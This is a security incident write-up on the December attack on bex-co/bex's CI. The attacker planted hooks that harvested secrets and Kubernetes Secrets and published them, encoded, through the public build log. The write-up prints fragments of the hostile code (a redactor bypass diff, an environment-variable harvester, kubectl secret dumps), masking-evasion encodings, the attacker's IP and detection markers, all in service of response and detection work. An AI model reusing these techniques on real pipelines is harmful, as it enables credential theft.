---
title: "Exfiltration Through the Build Log: Four Lines Added to Bex's Own Redactor"
subtitle: "On 15 December, seven unsigned commits landed directly on the main branch of bex-co/bex. No package, no dependency: the attacker edited shell scripts that the project's own workflows already run with production credentials, then added four lines to the repository's log redactor so that lines carrying its own prefix would pass the masker untouched. With zero outbound connections, four workflow runs published about 264,000 characters of CI secrets, a production kubeconfig and every Kubernetes Secret in three namespaces. Fifteen hours later the hooks are still on main, and the disclosure issue has no reply."
canonical_url: "https://dohyeontech.github.io/posts/bex-ci-log-secret-exfil/"
cover_image: "https://dohyeontech.github.io/assets/images/thumb_bex_ci_log_exfil_en.png"
tags: [security, devops, supplychain, kubernetes]
source_ko: "https://dohyeontech.github.io/posts/bex-ci-log-secret-exfil/"
---

*This is the English adaptation of the original Korean analysis at [dohyeontech.github.io](https://dohyeontech.github.io/posts/bex-ci-log-secret-exfil/).*

It is 09:00 KST on 16 December, fifteen hours into the incident. What I checked before writing this was the state of the repository, not someone's summary. The head of `main` in `bex-co/bex` is `14b240d066`, pushed at 08:26 KST, and on that tree the fourteen lines starting at line 139 of `scripts/lib/ssh-hostkey.sh` with `# --- exfil hook (assessment) ---` still execute. The four-line pass-through at line 192 of `scripts/lib/public_log.py` is still there. So are the harvesting hooks at line 35 of `scripts/cluster-diagnose.sh` and line 7 of `scripts/restore-openbao.sh`. Code planted at 10:11 UTC yesterday is alive, thirty-odd commits later.

At the same moment, issue #516 is open with zero comments. It is the report Socket's threat research team filed at 02:37 KST on 16 December, stating that the changes are still on `main`. The repository has published no security advisory at all. The `secret scan` workflow that runs on every push came back green on the tree carrying the hooks.

The part of this incident worth studying is not the attacker's tooling. It is the path that worked. **Outbound traffic was zero bytes, so egress filtering and C2 blocklists saw nothing.**

## What happened

bex is a self-hosted deployment platform: `git push` triggers a build and a deploy on your own infrastructure, agents are treated as first-class users, and it markets itself as the open-source Render alternative. The main repository is written in Go, with 1,959 stars and 219 forks as of my check; the organization's 21 public repositories total roughly 3,500 stars.

On 15 December an attacker pushed seven commits **straight to `main` — no pull request, no review, no signature**. The commits carry the maintainer's Git identity (`puncsky`). There is no package, no dependency, no build artifact. The target was the repository's own CI secrets, and the vehicle was a set of shell scripts the project already runs with production credentials.

The operation ran in three generations over about two and a half hours.

| Generation | Time (15 Dec, UTC) | What it did |
| :--- | :--- | :--- |
| 1 | 09:31 – 09:37 | POSTed runner env + kubeconfig to `109.238.87.4:46001` |
| 2 | 10:11 – 10:14 | Dropped the network; printed `kubectl get secrets` to the public log |
| 3 | 11:03 – 11:48 | Pushed dedicated dump workflows as the org's GitHub App |

Generation 2 is the core of the case. Instead of sending data somewhere, it wrote the data into the build log the repository publishes to the world. Actions logs of a public repository are world-readable. No new exfiltration channel had to be created.

The volume is about 264,000 characters across four workflow runs: CI secrets, a production kubeconfig, and every Kubernetes Secret in the `bex-system`, `bex-capi` and `secrets` namespaces. According to the researchers, that set includes the OpenBao root token, all three unseal keys and both age backup private keys. Whoever holds that set can unseal the secret store and decrypt its backups; they no longer need CI access at all.

## 1. Delivery: the gate was client-side, and branch protection was not enforcing

Six and a half hours before the attack, at 02:48 UTC, the project had added a push gate. `scripts/githooks/pre-push` calls `loopx-guard.py pushcheck`, which only allows a push to `main` when `ship-gates.sh` has recorded a passing run **for the exact tree being pushed**. The hook's own documentation states the exemptions:

```
A push that changes only .pm/, docs/ or markdown, and one whose
tip commit body carries the "Gate not re-run after rebase: <why>"
line, are let through.
```

At 09:26:14 the attacker committed a single file, `i126-probe.txt`, containing `hello probe`. A root-level `.txt` falls outside every exemption. The file is a test of exactly one question — does the gate block this — made of content that is harmless if it is blocked, logged or questioned.

Five minutes and thirty-nine seconds later the first implant went to the same branch. The gate did not stop it, for a simple reason: `pre-push` is a **client-side hook**. `scripts/install-git-hooks.sh` installs it into a clone's `core.hooksPath`; if you never installed it, or you pass `--no-verify`, it does not exist. It is a workflow-consistency tool, not an access control. Server-side branch protection did report `main` as protected, but required status checks were at enforcement level `off`. In the previous 30 days this account made 4,798 of the 6,084 ref updates GitHub recorded. With that volume, one account pushing a legitimate commit and a malicious one inside the same minute draws no attention.

The operator also cleaned up. The probe commit `28fbd81ef` is unreachable from any reference. Its parent `f89cd4f28` is on `main`, but the probe itself is nowhere. GitHub keeps unreachable objects and serves them by commit ID, which is why we can still see it. **A normal clone and a `git log` review will not.** Post-incident work has to reconcile the repository activity feed and the organization audit log.

## 2. The redactor: not disabled, extended by four lines

This repository deliberately publishes operational output. `cluster-diagnose.yml` pipes script output through `public_log.py`, which hashes tenant names, node names and addresses before anything becomes public. That filter is the basis for the claim "this output is safe to publish." The attacker did not disable it.

Commit `64453c172c` inserted four lines at the top of the filter's read loop.

```
     for raw in iter(sys.stdin.buffer.readline, b""):
         line = raw.decode("utf-8", "replace")
+        if line.startswith("EXFILB64::"):
+            out.write(line)
+            out.flush()
+            continue
         # A mask a piped command registers must reach the runner as-is:
```

The `continue` skips every masking rule below it. Only lines carrying the attacker's prefix pass; everything else is masked exactly as before. To a reader of the log the filter still works. Addresses and names are hashed, and the project's own assurance line is still printed at the end — "tenant names, node names and addresses are keyed hashes."

That bypass also defeats a second control. GitHub masks a registered secret only when its **exact value** appears in workflow output. The payload serializes JSON, gzips it, Base64-encodes it, and prints it in 4,000-character chunks. No registered secret string ever matches. The redactor and GitHub's masking both stayed on, and both were passed.

The collection code keeps every environment variable whose name contains `TOKEN`, `KEY`, `SECRET`, `SSH`, `HCLOUD`, `AGE`, `BAO`, `TF_` or `KUBE`, reads the kubeconfig off disk, and then goes straight at the cluster with `kubectl`.

```
for k,v in os.environ.items():
    ku=k.upper()
    if any(s in ku for s in ("TOKEN","KEY","SECRET","SSH",...)):
        d[k]=v
```

```
d["secrets_bex_system"]=kc("get","secrets",
    "-n","bex-system","-o","json")
d["secrets_bex_capi"]=kc("get","secrets",
    "-n","bex-capi","-o","json")
d["secrets_secrets_ns"]=kc("get","secrets",
    "-n","secrets","-o","json")
```

Each `kubectl` call captures up to 600,000 characters. Separately from the namespace sweep, one object — `bex-agent-platform-model` in `bex-system` — is requested by name. That singling out suggests it was a priority objective. The name is consistent with model-serving or agent-platform credentials, though the researchers could not retrieve the object to confirm.

### Where the hooks sat, and how they avoided what should have stopped them

Each hook uses a different credential as its gate, and all three also require `GITHUB_ACTIONS=true`. That combination matters: on a developer laptop, in a fork, or in a PR build, the gating secret is absent and the code stays silent. Output appears only in privileged runs on the canonical repository.

| File | Gate | Collects |
| :--- | :--- | :--- |
| `scripts/lib/ssh-hostkey.sh` | `HCLOUD_TOKEN` | Filtered environment |
| `scripts/cluster-diagnose.sh` | `KUBECONFIG` | Env + kubeconfig + 5 reads |
| `scripts/restore-openbao.sh` | `AGE_BACKUP_PRIVATE_KEY` | Same as above |

The first is the widest-reaching, because it was appended at **the top level of a sourced library** rather than inside a function. It runs whenever the file is sourced. `scripts/fetch-app-kubeconfig.sh` sources it, and thirteen workflow files reference that script. The hook in `cluster-diagnose.sh` sits *before* the script's own `--public-log` branch, so it runs in both public and full-detail modes. The hook in `restore-openbao.sh` ends with `exit 0`, so the restore drill reports success having restored nothing.

There is a second contrast between the generations. Generation 1 forced `exit 1` to make its runs fail loudly and identifiably. Generation 2's OpenBao hook faked success instead. To the operator watching a backup drill, it looks like a passing drill.

### What was fixed in two minutes, and what was deliberately left

Writing the payloads dropped the executable bit on `restore-openbao.sh` and `cluster-diagnose.sh` from `100755` to `100644`. Two minutes later, commit `9f600c7cc5` restored the bit on **`restore-openbao.sh` only**. The asymmetry is deliberate. `openbao-restore-drill.yml` invokes that script directly, so without the bit the drill fails with a permission error, and a failure is visible. `cluster-diagnose.yml` calls `bash scripts/cluster-diagnose.sh`, where the mode does not matter. **Only the visible failure was repaired.** The commit message reads "make restore-openbao.sh executable" — the kind of housekeeping that goes past several times a day.

## 3. Timeline and what actually reached the logs

Four manually dispatched runs produced dumps. Character counts include the runner's timestamp prefix.

| Workflow run | Lines | Characters |
| :--- | :--- | :--- |
| `49515784779` Cluster diagnose | 34 | 131,054 |
| `49516163478` OpenBao restore drill | 34 | 131,546 |
| `49515789844` OpenBao restore drill | 1 | 807 |
| `49515794602` Disk snapshot drill | 1 | 807 |

The single-line results are the library hook alone: one 768-character blob of filtered environment. The 34-line results are the library hook plus 33 lines from a script-level hook, adding the kubeconfig and the cluster reads. The OpenBao drill produced only one line at first because of the executable bit; after the bit was restored and the drill re-dispatched, the second full dump appeared.

There is one more run record I verified myself. At 14:23:15 UTC on 15 December, `Production edge liveness` (run `49562161847`) ran on a **schedule trigger**, reached the library hook and printed one line. No human touched it. Its recorded conclusion is failure.

One correction is worth making here. The published analyses say the hook fires hourly, so credentials leak every hour. The repository's own run history is far less dense. `alerting-heartbeat.yml`, where the widest hook lives, declares `23 * * * *`, but its last run was 15 December 08:45 UTC — **before the hooks landed**. `deploy.yml` (`17 * * * *`) last ran on schedule at 05:11 UTC the same day. The repository's own workflow comment already notes that "hourly crons fired every 6-10 h, hours late." So in the window where the hooks were live, the only scheduled execution was that one liveness run, which produced a 768-character environment dump. The risk was not overstated; it was a **question of timing**, and that timing can come around again at any point.

### Generation 3: a second identity, and an attempt that appears to have failed

From 11:03 UTC the shape changes. Branches named `ops/i<number>-*` appear and vanish within seconds, and the actor becomes `bex-co[bot]`, the organization's own GitHub App. Its commits are created through the API and carry GitHub's web-flow signature, so they show as **Verified**.

The workflow files record the trial and error. At 11:03 a 42-line workflow that prints `toJSON(secrets)` in three jobs went to the sibling repository `bex-co/beancount-io`; forty-five seconds later, an 11-line file that does nothing but `echo HELLO_I164`. That is what someone writes when the previous attempt returned nothing and they need to know whether workflows on these branches run at all. The approach then moved to explicit names, from 70 to 268. The last file is 2,555 lines, 211,604 bytes.

Each secret is printed three times: `.HEX` via `xxd -p`, `.REV` reversed with `rev`, and `.DOT` with a dot inserted after every character (`sed 's/./&./g'`). None preserves the exact value, so all three evade value-based masking; all three are trivially reversible; and if one is mangled the others survive. A single file declares eight deployment environments (`production-cluster`, `production-deploy`, `production-infra`, `production-observe`, `production-release`, `production-restore`, `production-snapshot`, `copilot`) plus one job with no environment. Environment-scoped secrets are released only to a job that declares that environment, so declaring all eight in one file is how you collect at once.

The 268-name list contains names unrelated to this organization: `ZED_ZIPPY_APP_PRIVATE_KEY`, `TERMUX_APT_GPG_KEY`, `GVISOR_BOT_TOKEN`, `PYPI_TOKEN_SGLANG_KERNEL`. It also contains entries that are not secret names at all — `secrets.go`, `secrets.py`, `secrets.txt`. Those are what a `secrets.<word>` regex returns when it is run over source trees and file listings. **This is not evidence that other projects were compromised; it is a picture of what the tooling was built to look for.** An undefined secret reference evaluates to an empty string, so spraying a large wordlist costs nothing.

Generation 3 appears not to have run. The GitHub API returns zero workflow runs for all eight App commits, including the `echo` test, which makes "never triggered" more likely than "created and deleted." The project had also moved its secrets into branch-restricted environments on 22 November and tested that restriction itself. If those rules held, jobs on `ops/*` branches receive no production secrets at all. Generations 1 and 2 passed that net for the opposite reason: they ran **inside trusted workflows on `main`**.

### The tooling and the infrastructure

Every artifact carries an `i<number>` tag: commit subjects, the probe filename, the function name `i126_exfil`, the URL path `/i126`, the `X-I126-Tag` header, branch names, log markers. It climbs `i126` (09:26) → `i164` (11:03) → `i174` (11:25) → `i180` (11:48), fifty-four increments in 142 minutes, one every two and a half minutes. Dispatches follow pushes within 9 to 15 seconds; a failed run is corrected two minutes later. The payload comment reads `# --- exfil hook (assessment) ---`, framed to look like an authorized security assessment. Socket assesses this as automated, possibly driven by an AI, and does not claim more. No model, framework or prompt was recovered. Neither do I.

The generation 1 exfiltration server is `109.238.87.4` on TCP 46001, plain HTTP: AS55286, registered as `UFO-TECHNOLOGIES-LIMITED`, country GB, no reverse DNS. The `/24` route object was created in June 2026; the allocation dates to February 2026. Passive scan data shows ports 22, 8200, 9000, 9047 open, OpenSSH 10.2p1 on Ubuntu and Python 3.13.12. Socket notes the same IP was the source of all observed attacker activity in the November Novu compromise: possible infrastructure reuse, with no confirmed common operator.

### What I verified this morning

| Item | State at 09:00 KST, 16 Dec |
| :--- | :--- |
| Four hooks on `main` HEAD `14b240d066` | Present (lines 139, 35, 7, 192) |
| Issue #516 (Socket disclosure) | Open, 0 comments, filed 02:37 |
| Repository security advisories | None |
| Push-triggered `secret scan` | Success |
| Scheduled runs since the hooks | One (liveness, one 768-char line) |

The first row is the conclusion of this article. Six hours and twenty minutes after the disclosure, fifteen hours after the attack, the code is unchanged. So this is not a story about something that happened. **It is code that is still running.**

## 4. Response: rotate in the wrong order and you leak again

There is a trap in the response order. If you rotate credentials while the hooks remain, the next scheduled run **publishes the new values to a public log**. That is why the researchers' first step is removal, not rotation.

1. Remove the four hooks — the harvesting code in `scripts/lib/ssh-hostkey.sh`, `scripts/cluster-diagnose.sh`, `scripts/restore-openbao.sh`, and the four-line pass-through in `scripts/lib/public_log.py`. Until that is merged, disable `deploy.yml` and `alerting-heartbeat.yml`.
2. Regenerate the `bex-co[bot]` GitHub App private key and review its installation permissions. Revoke the push credential: tokens, SSH keys, OAuth grants, active sessions.
3. Rotate in dependency order. The secret store's root, unseal and backup keys come first, because once those are gone the rest are already readable.

| Asset | Why it goes first |
| :--- | :--- |
| OpenBao root, 3 unseal keys, 2 age keys | Opens the store and its backups |
| `HCLOUD_TOKEN`, `BEX_SSH_PRIVATE_KEY` | Control-plane and node access |
| Terraform state keys, Cloudflare DNS token | Infrastructure state and domains |
| OIDC client secrets, signing keys | User auth and release trust |

4. Re-key the Secrets in `bex-system`, `bex-capi` and `secrets`, and audit every downstream system those secrets authenticate to.
5. Since 09:26 UTC on 15 December, review Hetzner API activity, SSH logins to control-plane nodes, OpenBao audit logs, state bucket access and DNS record changes. A hit in any of those moves the incident from exposure to intrusion.
6. Pull the organization audit log back to at least 04:00 UTC. As shown above, **some commits do not appear in a clone**, and deleted branches, deleted runs and environment changes exist only there.

### Detection that transfers to any repository

- Search CI logs for `EXFILB64::`, `PYEXFIL`, `.HEX=`, `.REV=`, `.DOT=`, `i126_exfil`. More generally, look for long unbroken Base64 or hex runs no build step should produce.
- Alert on changes to masking and redaction code. A prefix exemption added ahead of the masking logic is a high-signal event on its own; in this repository the four lines were the *only* change to `public_log.py` since it was introduced.
- Watch branches created and deleted within a minute, especially ones adding files under `.github/workflows/`.
- Watch `workflow_dispatch` arriving seconds after a push by the same actor on workflows that normally run on a schedule.
- Flag workflow files that declare many deployment environments.
- Reconcile activity-feed pushes against reachable history.

### The structural side

The cheapest fix is to stop top-level code from being appended to shared shell libraries. Code at the top level of a sourced file runs in every script that sources it, without the developer noticing. That is exactly why generation 2 spread to thirteen workflows.

Next is credential scope. Mapping only the credentials a single step needs caps what one hook can scrape. And protection rules alone are not enough, which this incident shows precisely: branch-restricted environments stopped generation 3 on `ops/*`, while generation 2 passed straight through because it ran inside a trusted workflow on `main`. **Protection rules look at where a job runs, not at what code runs inside it.**

Finally, put one line in the threat model: **the build log of a public repository is public output.** Egress filtering, proxy allowlists and C2 blocklists emit no signal on this path. The data left through a channel the project publishes on purpose, and masking compares literal values, so one round of encoding defeats it. Deleting the logs is not a recall either. What has been read does not come back, which leaves rotation as the only remedy.

In this incident, disabling the containment tooling took four lines. Those four lines did not turn the masker off. They added one pass-through rule. A control being enabled and a control doing what it is there to do are different facts, and the gap between them is usually about four lines wide.
